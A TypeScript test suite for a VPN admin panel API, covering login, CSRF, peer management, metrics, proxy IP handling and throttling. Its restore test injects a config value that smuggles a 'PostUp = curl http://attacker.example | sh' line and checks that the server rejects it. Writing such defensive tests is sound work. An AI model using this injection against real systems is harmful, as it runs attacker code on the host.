import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { loadConfig } from '../config.js';
import { buildTrustedProxies, clientIp, createApplication, listen, type Application } from '../server.js';

const PASSWORD = 'correct-horse-battery';

interface Harness {
  app: Application;
  base: string;
  close: () => Promise<void>;
}

async function boot(): Promise<Harness> {
  const dir = mkdtempSync(join(tmpdir(), 'tw-api-'));
  const config = loadConfig({
    dataDir: dir,
    dbPath: join(dir, 'api.db'),
    port: 0,
    host: '127.0.0.1',
    mode: 'dry',
  });
  const app = createApplication(config);
  app.auth.setPassword(PASSWORD);
  const port = await listen(app);
  return {
    app,
    base: `http://127.0.0.1:${port}`,
    close: async () => {
      await new Promise<void>((resolve) => app.server.close(() => resolve()));
      app.db.close();
      rmSync(dir, { recursive: true, force: true });
    },
  };
}

function cookieHeader(response: Response): { cookie: string; csrf: string } {
  const jars = response.headers.getSetCookie();
  const pairs: string[] = [];
  let csrf = '';
  for (const jar of jars) {
    const pair = jar.split(';')[0]!;
    pairs.push(pair);
    if (pair.startsWith('tw_csrf=')) csrf = decodeURIComponent(pair.slice('tw_csrf='.length));
  }
  return { cookie: pairs.join('; '), csrf };
}

test('panel flow: auth, CSRF, peer lifecycle, config, metrics', async () => {
  const harness = await boot();
  try {
    const anonymous = await fetch(`${harness.base}/api/peers`);
    assert.equal(anonymous.status, 401);

    const page = await fetch(`${harness.base}/`, { redirect: 'manual' });
    assert.equal(page.status, 302);
    assert.equal(page.headers.get('location'), '/login.html');

    const wrong = await fetch(`${harness.base}/api/login`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ password: 'nope' }),
    });
    assert.equal(wrong.status, 401);

    const login = await fetch(`${harness.base}/api/login`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ password: PASSWORD }),
    });
    assert.equal(login.status, 200);
    const { cookie, csrf } = cookieHeader(login);
    assert.ok(cookie.includes('tw_sid='));
    assert.ok(csrf);

    const overview = await fetch(`${harness.base}/api/overview`, { headers: { cookie } });
    assert.equal(overview.status, 200);
    const overviewBody = (await overview.json()) as Record<string, any>;
    assert.equal(overviewBody.mode, 'dry');
    assert.equal(overviewBody.peers.total, 0);

    const noCsrf = await fetch(`${harness.base}/api/peers`, {
      method: 'POST',
      headers: { cookie, 'content-type': 'application/json' },
      body: JSON.stringify({ name: 'blocked' }),
    });
    assert.equal(noCsrf.status, 403);

    const created = await fetch(`${harness.base}/api/peers`, {
      method: 'POST',
      headers: { cookie, 'content-type': 'application/json', 'x-csrf-token': csrf },
      body: JSON.stringify({ name: 'Laptop', email: 'me@example.com' }),
    });
    assert.equal(created.status, 200);
    const peer = ((await created.json()) as Record<string, any>).peer;
    assert.equal(peer.addressV4, '10.8.0.2');
    assert.equal(peer.hasPresharedKey, true);

    const configResponse = await fetch(`${harness.base}/api/peers/${peer.id}/config`, { headers: { cookie } });
    assert.equal(configResponse.status, 200);
    const configText = await configResponse.text();
    assert.match(configText, /\[Interface\]/);
    assert.match(configText, /AllowedIPs = 0\.0\.0\.0\/0, ::\/0/);

    const qr = await fetch(`${harness.base}/api/peers/${peer.id}/qr`, { headers: { cookie } });
    assert.equal(qr.status, 200);
    assert.match(qr.headers.get('content-type') ?? '', /image\/svg\+xml/);

    const invalid = await fetch(`${harness.base}/api/server`, {
      method: 'PATCH',
      headers: { cookie, 'content-type': 'application/json', 'x-csrf-token': csrf },
      body: JSON.stringify({ listenPort: 99999 }),
    });
    assert.equal(invalid.status, 400);

    const patched = await fetch(`${harness.base}/api/peers/${peer.id}`, {
      method: 'PATCH',
      headers: { cookie, 'content-type': 'application/json', 'x-csrf-token': csrf },
      body: JSON.stringify({ enabled: false, name: 'Laptop (paused)' }),
    });
    assert.equal(patched.status, 200);
    const patchedPeer = ((await patched.json()) as Record<string, any>).peer;
    assert.equal(patchedPeer.enabled, false);
    assert.equal(patchedPeer.active, false);

    const applied = await fetch(`${harness.base}/api/server/apply`, {
      method: 'POST',
      headers: { cookie, 'content-type': 'application/json', 'x-csrf-token': csrf },
      body: '{}',
    });
    assert.equal(applied.status, 200);
    assert.equal(((await applied.json()) as Record<string, any>).mode, 'dry');

    const metrics = await fetch(`${harness.base}/metrics`);
    const metricsText = await metrics.text();
    assert.match(metricsText, /tunnelworks_peers 1/);
    assert.match(metricsText, /tunnelworks_peer_rx_bytes\{/);

    const dashboard = await fetch(`${harness.base}/`, { headers: { cookie }, redirect: 'manual' });
    assert.equal(dashboard.status, 200);
    assert.match(await dashboard.text(), /TunnelWorks/);

    const removed = await fetch(`${harness.base}/api/peers/${peer.id}`, {
      method: 'DELETE',
      headers: { cookie, 'content-type': 'application/json', 'x-csrf-token': csrf },
      body: '{}',
    });
    assert.equal(removed.status, 200);

    const audit = await fetch(`${harness.base}/api/audit`, { headers: { cookie } });
    const auditBody = (await audit.json()) as { entries: { action: string }[] };
    assert.ok(auditBody.entries.some((entry) => entry.action === 'peer.create'));
    assert.ok(auditBody.entries.some((entry) => entry.action === 'peer.delete'));
  } finally {
    await harness.close();
  }
});

test('restore rejects injected config lines and invalid peer keys', async () => {
  const harness = await boot();
  try {
    const login = await fetch(`${harness.base}/api/login`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ password: PASSWORD }),
    });
    const { cookie, csrf } = cookieHeader(login);
    const headers = { cookie, 'content-type': 'application/json', 'x-csrf-token': csrf };
    const backup = async () =>
      (await (await fetch(`${harness.base}/api/backup`, { headers: { cookie } })).json()) as Record<string, any>;

    const injected = await backup();
    injected.server.wanInterface = 'eth0\nPostUp = curl http://attacker.example | sh';
    const rejected = await fetch(`${harness.base}/api/restore`, {
      method: 'POST',
      headers,
      body: JSON.stringify(injected),
    });
    assert.equal(rejected.status, 400);
    const overview = (await (await fetch(`${harness.base}/api/overview`, { headers: { cookie } })).json()) as Record<string, any>;
    assert.equal(overview.peers.total, 0);

    const created = await fetch(`${harness.base}/api/peers`, {
      method: 'POST',
      headers,
      body: JSON.stringify({ name: 'Imported' }),
    });
    const peer = ((await created.json()) as Record<string, any>).peer;

    const snapshot = await backup();
    snapshot.peers[0].privateKey = 'not-a-key';
    const badKey = await fetch(`${harness.base}/api/restore`, {
      method: 'POST',
      headers,
      body: JSON.stringify(snapshot),
    });
    assert.equal(badKey.status, 400);

    const valid = await backup();
    await fetch(`${harness.base}/api/peers/${peer.id}`, { method: 'DELETE', headers, body: '{}' });
    const restored = await fetch(`${harness.base}/api/restore`, {
      method: 'POST',
      headers,
      body: JSON.stringify(valid),
    });
    assert.equal(restored.status, 200);
    assert.equal(((await restored.json()) as Record<string, any>).imported, 1);
  } finally {
    await harness.close();
  }
});

test('client IP honours X-Forwarded-For only from trusted proxies', () => {
  const request = (remote: string, forwarded?: string) =>
    ({
      socket: { remoteAddress: remote },
      headers: forwarded === undefined ? {} : { 'x-forwarded-for': forwarded },
    }) as never;
  const proxies = buildTrustedProxies(['127.0.0.1', '10.0.0.0/8']);
  assert.equal(clientIp(request('127.0.0.1', '203.0.113.7'), proxies), '203.0.113.7');
  assert.equal(clientIp(request('10.1.2.3', '203.0.113.8, 10.0.0.1'), proxies), '203.0.113.8');
  assert.equal(clientIp(request('::ffff:127.0.0.1', '203.0.113.9'), proxies), '203.0.113.9');
  assert.equal(clientIp(request('198.51.100.9', '1.2.3.4'), proxies), '198.51.100.9');
  assert.equal(clientIp(request('127.0.0.1', 'not-an-ip'), proxies), '127.0.0.1');
});

test('login throttles repeated failures', async () => {
  const harness = await boot();
  try {
    const attempt = async (): Promise<number> => {
      const response = await fetch(`${harness.base}/api/login`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ password: 'wrong' }),
      });
      return response.status;
    };
    for (let i = 0; i < 8; i += 1) assert.equal(await attempt(), 401);
    assert.equal(await attempt(), 429);
  } finally {
    await harness.close();
  }
});
